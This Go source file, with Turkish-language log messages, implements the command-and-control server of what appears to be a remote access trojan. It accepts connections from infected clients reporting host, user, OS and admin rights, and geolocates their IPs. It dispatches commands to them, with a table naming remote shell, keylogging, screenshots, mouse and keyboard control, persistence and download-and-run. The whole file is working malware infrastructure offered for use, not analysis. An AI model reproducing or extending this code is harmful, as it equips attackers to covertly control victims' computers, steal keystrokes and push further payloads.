package c2

import (
	"bufio"
	"crypto/rand"
	"encoding/hex"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"log"
	"net"
	"os"
	"path/filepath"
	"sort"
	"strings"
	"sync"
	"time"

	"abricothe/internal/geo"
)

const (
	maxLine          = 64 << 20 // 64 MB
	heartbeatEvery   = 20 * time.Second
	offlineAfter     = 70 * time.Second
	offlineScanEvery = 10 * time.Second
	silenceLimit     = 90 * time.Second
	eventRing        = 200
	clientsFile      = "clients.json"
	writeTimeout     = 10 * time.Second
)

type Event struct {
	T string `json:"t"`
	M string `json:"m"`
}

type ClientInfo struct {
	ID          string `json:"id"`
	Host        string `json:"host"`
	User        string `json:"user"`
	OS          string `json:"os"`
	Arch        string `json:"arch"`
	Ver         string `json:"ver"`
	IP          string `json:"ip"`
	Elevated    bool   `json:"elevated"`
	Online      bool   `json:"online"`
	LastSeen    int64  `json:"last_seen"`
	Country     string `json:"country"`
	CountryName string `json:"country_name"`
}

type Stats struct {
	Online  int `json:"online"`
	Total   int `json:"total"`
	Offline int `json:"offline"`
	Pending int `json:"pending"`
}

type State struct {
	Stats   Stats        `json:"stats"`
	Clients []ClientInfo `json:"clients"`
	Events  []Event      `json:"events"`
}

type Result struct {
	Status  string 
	Payload string 
}

type rec struct {
	info       ClientInfo
	conn       net.Conn
	wmu        sync.Mutex
	lastSeen   time.Time
	geoPending bool
}

type resp struct {
	status  string
	payload string
}

type pend struct {
	owner string
	ch    chan resp
}

type Server struct {
	mu        sync.Mutex
	clients   map[string]*rec
	pending   map[string]*pend
	events    []Event
	ln        net.Listener
	root      string
	log       *log.Logger
	geo       *geo.Resolver
	dirty     bool
	closed    bool
	stopCh    chan struct{}
	wg        sync.WaitGroup
	onConnect func(id string) 
}

func New(root string, g *geo.Resolver, logger *log.Logger) *Server {
	if logger == nil {
		logger = log.Default()
	}
	s := &Server{
		clients: make(map[string]*rec),
		pending: make(map[string]*pend),
		root:    root,
		log:     logger,
		geo:     g,
		stopCh:  make(chan struct{}),
	}
	s.loadClients()
	if s.addWork() {
		go s.offlineScanner()
	}
	return s
}

func (s *Server) SetOnConnect(f func(id string)) {
	s.mu.Lock()
	s.onConnect = f
	s.mu.Unlock()
}

func (s *Server) addWork() bool {
	s.mu.Lock()
	defer s.mu.Unlock()
	if s.closed {
		return false
	}
	s.wg.Add(1)
	return true
}

func (s *Server) Start(port int) error {
	if port <= 0 || port > 65535 {
		return fmt.Errorf("geçersiz c2_port: %d", port)
	}
	ln, err := net.Listen("tcp", fmt.Sprintf("0.0.0.0:%d", port))
	if err != nil {
		return fmt.Errorf("c2 dinleyicisi başlatılamadı (port %d): %w", port, err)
	}
	s.mu.Lock()
	if s.closed {
		s.mu.Unlock()
		_ = ln.Close()
		return errors.New("sunucu kapanıyor")
	}
	old := s.ln
	s.ln = ln
	s.wg.Add(1)
	s.mu.Unlock()
	if old != nil {
		_ = old.Close()
	}
	go s.acceptLoop(ln)
	s.log.Printf("C2 dinleyici: 0.0.0.0:%d", port)
	return nil
}

func (s *Server) Close() {
	s.mu.Lock()
	if s.closed {
		s.mu.Unlock()
		return
	}
	s.closed = true
	close(s.stopCh)
	ln := s.ln
	s.ln = nil
	conns := make([]net.Conn, 0, len(s.clients))
	for _, c := range s.clients {
		if c.conn != nil {
			conns = append(conns, c.conn)
			c.conn = nil
		}
	}
	s.mu.Unlock()

	if ln != nil {
		_ = ln.Close()
	}
	for _, c := range conns {
		_ = c.Close()
	}
	if err := s.saveClients(); err != nil {
		s.log.Printf("clients.json kaydedilemedi: %v", err)
	}

	done := make(chan struct{})
	go func() { s.wg.Wait(); close(done) }()
	select {
	case <-done:
	case <-time.After(5 * time.Second):
		s.log.Printf("c2 kapanış zaman aşımı (goroutine'ler sürüyor olabilir)")
	}
}

func (s *Server) acceptLoop(ln net.Listener) {
	defer s.wg.Done()
	for {
		conn, err := ln.Accept()
		if err != nil {
			s.mu.Lock()
			current := s.ln == ln
			closed := s.closed
			s.mu.Unlock()
			if !current || closed {
				return 
			}
			s.log.Printf("c2 accept hatası: %v", err)
			select {
			case <-s.stopCh:
				return
			case <-time.After(250 * time.Millisecond):
			}
			continue
		}
		if !s.addWork() {
			_ = conn.Close()
			return
		}
		go func() {
			s.handleConn(conn)
		}()
	}
}

func (s *Server) handleConn(conn net.Conn) {
	defer func() {
		_ = conn.Close()
		s.wg.Done() 
	}()

	remoteIP, _, _ := net.SplitHostPort(conn.RemoteAddr().String())
	_ = conn.SetReadDeadline(time.Now().Add(silenceLimit))
	br := bufio.NewReaderSize(conn, 4096)

	line, err := readLine(br, maxLine)
	if err != nil {
		s.log.Printf("c2 ilk satır okunamadı (%s): %v", remoteIP, err)
		return
	}
	fields := strings.Split(line, "\t")
	if len(fields) != 8 || fields[0] != "HELLO" {
		s.log.Printf("c2 HELLO bekleniyordu (%s): %q", remoteIP, truncate(line, 120))
		return
	}
	id := sanitize(fields[1])
	if !validID(id) {
		s.log.Printf("c2 geçersiz id (%s): %q", remoteIP, id)
		return
	}

	now := time.Now()
	info := ClientInfo{
		ID:       id,
		Host:     sanitize(fields[2]),
		User:     sanitize(fields[3]),
		OS:       sanitize(fields[4]),
		Arch:     sanitize(fields[5]),
		Ver:      sanitize(fields[6]),
		Elevated: fields[7] == "1",
		IP:       sanitize(remoteIP),
		Online:   true,
		LastSeen: now.Unix(),
	}

	s.mu.Lock()
	c, existed := s.clients[id]
	if !existed {
		c = &rec{info: info}
		s.clients[id] = c
	} else {
		if c.info.IP != info.IP {
			c.info.IP = info.IP
		}
		c.info.Host, c.info.User, c.info.OS, c.info.Arch = info.Host, info.User, info.OS, info.Arch
		c.info.Ver, c.info.Elevated = info.Ver, info.Elevated
	}
	wasOnline := c.info.Online && c.conn != nil
	oldConn := c.conn
	c.conn = conn
	c.info.Online = true
	c.info.LastSeen = now.Unix()
	c.lastSeen = now
	needGeo := c.info.Country == "" && !c.geoPending
	if needGeo {
		c.geoPending = true
	}
	s.dirty = true
	ip := c.info.IP
	s.mu.Unlock()

	if s.onConnect != nil {
		go s.onConnect(id)
	}

	if oldConn != nil && oldConn != conn {
		_ = oldConn.Close() 
	}
	if !wasOnline {
		s.AddEvent("istemci bağlandı — " + ip)
	}
	if needGeo && s.geo != nil {
		cid := id
		s.geo.LookupAsync(ip, func(res geo.Result) {
			if res == (geo.Result{}) {
				return
			}
			s.mu.Lock()
			if cur, ok := s.clients[cid]; ok {
				cur.info.Country = res.Country
				cur.info.CountryName = res.CountryName
				cur.geoPending = false
				s.dirty = true
			}
			s.mu.Unlock()
		})
	}
	if err := s.saveClients(); err != nil {
		s.log.Printf("clients.json yazılamadı: %v", err)
	}

	for {
		line, err := readLine(br, maxLine)
		if err != nil {
			if !errors.Is(err, io.EOF) && !isTimeout(err) {
				s.log.Printf("c2 okuma hatası (%s): %v", ip, err)
			}
			break
		}
		_ = conn.SetReadDeadline(time.Now().Add(silenceLimit))
		parts := strings.Split(line, "\t")
		switch parts[0] {
		case "HEARTBEAT":
			if len(parts) < 2 || parts[1] != id {
				continue
			}
			s.touch(id, conn)
		case "RESP":
			if len(parts) < 5 || parts[1] != id {
				continue
			}
			s.deliver(parts[2], parts[3], parts[4])
		default:
		}
	}

	s.mu.Lock()
	cur := s.clients[id]
	wasOn := false
	if cur != nil && cur.conn == conn {
		wasOn = cur.info.Online
		cur.conn = nil
		cur.info.Online = false
		cur.info.LastSeen = time.Now().Unix()
		s.dirty = true
	}
	s.mu.Unlock()
	if wasOn {
		s.AddEvent("istemci ayrıldı — " + ip)
	}
	s.failOwnerPending(id, "istemci bağlantısı koptu")
}

func (s *Server) touch(id string, conn net.Conn) {
	s.mu.Lock()
	c := s.clients[id]
	if c == nil || c.conn != conn {
		s.mu.Unlock()
		return
	}
	now := time.Now()
	transition := !c.info.Online
	c.lastSeen = now
	c.info.LastSeen = now.Unix()
	if transition {
		c.info.Online = true
	}
	ip := c.info.IP
	s.mu.Unlock()
	if transition {
		s.AddEvent("istemci bağlandı — " + ip)
	}
}

func (s *Server) deliver(reqid, status, payload string) {
	s.mu.Lock()
	p := s.pending[reqid]
	if p != nil {
		delete(s.pending, reqid)
	}
	s.mu.Unlock()
	if p == nil {
		return
	}
	select {
	case p.ch <- resp{status: status, payload: payload}:
	default:
	}
}

func (s *Server) dropPending(reqid string) {
	s.mu.Lock()
	delete(s.pending, reqid)
	s.mu.Unlock()
}

func (s *Server) failOwnerPending(owner, msg string) {
	s.mu.Lock()
	var hit []*pend
	for k, p := range s.pending {
		if p.owner == owner {
			hit = append(hit, p)
			delete(s.pending, k)
		}
	}
	s.mu.Unlock()
	for _, p := range hit {
		select {
		case p.ch <- resp{status: "GONE", payload: msg}:
		default:
		}
	}
}

func (s *Server) offlineScanner() {
	defer s.wg.Done()
	t := time.NewTicker(offlineScanEvery)
	defer t.Stop()
	for {
		select {
		case <-s.stopCh:
			return
		case <-t.C:
			now := time.Now()
			type drop struct {
				id string
				ip string
			}
			var off []drop
			s.mu.Lock()
			for id, c := range s.clients {
				if c.info.Online && now.Sub(c.lastSeen) > offlineAfter {
					c.info.Online = false
					c.info.LastSeen = now.Unix()
					off = append(off, drop{id: id, ip: c.info.IP})
					s.dirty = true
				}
			}
			needSave := s.dirty
			s.mu.Unlock()
			for _, d := range off {
				s.AddEvent("istemci ayrıldı — " + d.ip)
				s.failOwnerPending(d.id, "istemci çevrimdışı")
			}
			if needSave {
				if err := s.saveClients(); err != nil {
					s.log.Printf("clients.json yazılamadı: %v", err)
				}
			}
		}
	}
}

func CommandTimeout(cmd string) time.Duration {
	if t, ok := map[string]time.Duration{
		"shell":      35 * time.Second,
		"ps":         10 * time.Second,
		"kill":       5 * time.Second,
		"ls":         10 * time.Second,
		"read":       60 * time.Second,
		"write":      60 * time.Second,
		"screenshot": 15 * time.Second,
		"keylog":     6 * time.Second,
		"click":      5 * time.Second,
		"type":       5 * time.Second,
		"key":        5 * time.Second,
		"persist":    15 * time.Second,
		"uninstall":  10 * time.Second,
		"chat":       60 * time.Second,
		"dlrun":      60 * time.Second,
	}[cmd]; ok {
		return t
	}
	return 30 * time.Second
}

func (s *Server) SendCommand(id, cmd, argsB64 string, timeout time.Duration) (Result, error) {
	s.mu.Lock()
	c := s.clients[id]
	if c == nil {
		s.mu.Unlock()
		return Result{}, errors.New("istemci bulunamadı")
	}
	conn := c.conn
	if conn == nil || !c.info.Online {
		s.mu.Unlock()
		return Result{}, errors.New("istemci çevrimdışı")
	}
	reqid := newReqID()
	ch := make(chan resp, 1)
	s.pending[reqid] = &pend{owner: id, ch: ch}
	s.mu.Unlock()

	line := "CMD\t" + reqid + "\t" + cmd + "\t" + argsB64 + "\n"
	if err := c.write(line); err != nil {
		s.dropPending(reqid)
		return Result{}, fmt.Errorf("komut gönderilemedi: %w", err)
	}

	timer := time.NewTimer(timeout)
	defer timer.Stop()
	select {
	case r := <-ch:
		s.dropPending(reqid)
		if r.status == "GONE" {
			return Result{}, errors.New(r.payload)
		}
		if r.status != "OK" && r.status != "ERR" {
			return Result{}, errors.New("geçersiz yanıt")
		}
		return Result{Status: r.status, Payload: r.payload}, nil
	case <-timer.C:
		s.dropPending(reqid)
		return Result{}, errors.New("zaman aşımı")
	case <-s.stopCh:
		s.dropPending(reqid)
		return Result{}, errors.New("sunucu kapanıyor")
	}
}

func (r *rec) write(line string) error {
	r.wmu.Lock()
	defer r.wmu.Unlock()
	if r.conn == nil {
		return errors.New("bağlantı yok")
	}
	_ = r.conn.SetWriteDeadline(time.Now().Add(writeTimeout))
	_, err := io.WriteString(r.conn, line)
	return err
}

func (s *Server) Info(id string) (ClientInfo, bool) {
	s.mu.Lock()
	defer s.mu.Unlock()
	c, ok := s.clients[id]
	if !ok {
		return ClientInfo{}, false
	}
	return c.info, true
}

func (s *Server) AddEvent(msg string) {
	ev := Event{T: time.Now().Format("15:04:05"), M: msg}
	s.mu.Lock()
	s.events = append(s.events, ev)
	if len(s.events) > eventRing {
		trimmed := make([]Event, eventRing)
		copy(trimmed, s.events[len(s.events)-eventRing:])
		s.events = trimmed
	}
	s.mu.Unlock()
}

func (s *Server) Snapshot() State {
	s.mu.Lock()
	defer s.mu.Unlock()
	st := State{
		Clients: make([]ClientInfo, 0, len(s.clients)),
		Events:  make([]Event, len(s.events)),
		Stats:   Stats{Total: len(s.clients), Pending: len(s.pending)},
	}
	for _, c := range s.clients {
		info := c.info
		info.Online = info.Online && c.conn != nil
		if info.Online {
			st.Stats.Online++
		} else {
			st.Stats.Offline++
		}
		st.Clients = append(st.Clients, info)
	}
	copy(st.Events, s.events)
	sort.Slice(st.Clients, func(i, j int) bool {
		a, b := st.Clients[i], st.Clients[j]
		if a.Online != b.Online {
			return a.Online
		}
		return a.LastSeen > b.LastSeen
	})
	return st
}

func (s *Server) clientsPath() string {
	return filepath.Join(s.root, "data", clientsFile)
}

func (s *Server) loadClients() {
	data, err := os.ReadFile(s.clientsPath())
	if err != nil {
		return
	}
	var list []ClientInfo
	if err := json.Unmarshal(data, &list); err != nil {
		s.log.Printf("clients.json okunamadı: %v", err)
		return
	}
	s.mu.Lock()
	defer s.mu.Unlock()
	for _, info := range list {
		if info.ID == "" || !validID(info.ID) {
			continue
		}
		info.Online = false
		if _, ok := s.clients[info.ID]; !ok {
			s.clients[info.ID] = &rec{info: info}
		}
	}
}

func (s *Server) saveClients() error {
	s.mu.Lock()
	list := make([]ClientInfo, 0, len(s.clients))
	for _, c := range s.clients {
		info := c.info
		info.Online = false
		list = append(list, info)
	}
	s.dirty = false
	s.mu.Unlock()
	if len(list) == 0 {
		return nil 
	}
	sort.Slice(list, func(i, j int) bool { return list[i].ID < list[j].ID })
	b, err := json.MarshalIndent(list, "", "  ")
	if err != nil {
		return err
	}
	b = append(b, '\n')
	dir := filepath.Join(s.root, "data")
	if err := os.MkdirAll(dir, 0o755); err != nil {
		return err
	}
	path := s.clientsPath()
	tmp := path + ".tmp"
	if err := os.WriteFile(tmp, b, 0o644); err != nil {
		return err
	}
	if err := os.Rename(tmp, path); err != nil {
		_ = os.Remove(tmp)
		return err
	}
	return nil
}

func readLine(r *bufio.Reader, max int) (string, error) {
	var out []byte
	for {
		chunk, err := r.ReadSlice('\n')
		if len(chunk) > 0 {
			out = append(out, chunk...)
			if len(out) > max {
				return "", fmt.Errorf("satır limiti aşıldı (%d bayt)", max)
			}
		}
		if err == bufio.ErrBufferFull {
			continue
		}
		if err != nil {
			if len(out) > 0 && errors.Is(err, io.EOF) {
				return string(out), io.EOF
			}
			return "", err
		}
		out = out[:len(out)-1] // '\n'
		if len(out) > 0 && out[len(out)-1] == '\r' {
			out = out[:len(out)-1]
		}
		return string(out), nil
	}
}

func newReqID() string {
	b := make([]byte, 6)
	if _, err := rand.Read(b); err != nil {
		return fmt.Sprintf("%012x", time.Now().UnixNano())
	}
	return hex.EncodeToString(b)
}

func validID(id string) bool {
	if len(id) != 16 {
		return false
	}
	_, err := hex.DecodeString(id)
	return err == nil
}

func sanitize(s string) string {
	s = strings.TrimSpace(s)
	var b strings.Builder
	b.Grow(len(s))
	for _, r := range s {
		if r == '\t' || r == '\n' || r == '\r' || r < 0x20 || r == 0x7f {
			b.WriteRune(' ')
			continue
		}
		b.WriteRune(r)
	}
	out := b.String()
	if len(out) > 200 {
		out = out[:200]
	}
	return out
}

func truncate(s string, n int) string {
	if len(s) <= n {
		return s
	}
	return s[:n] + "..."
}

func isTimeout(err error) bool {
	var ne net.Error
	return errors.As(err, &ne) && ne.Timeout()
}
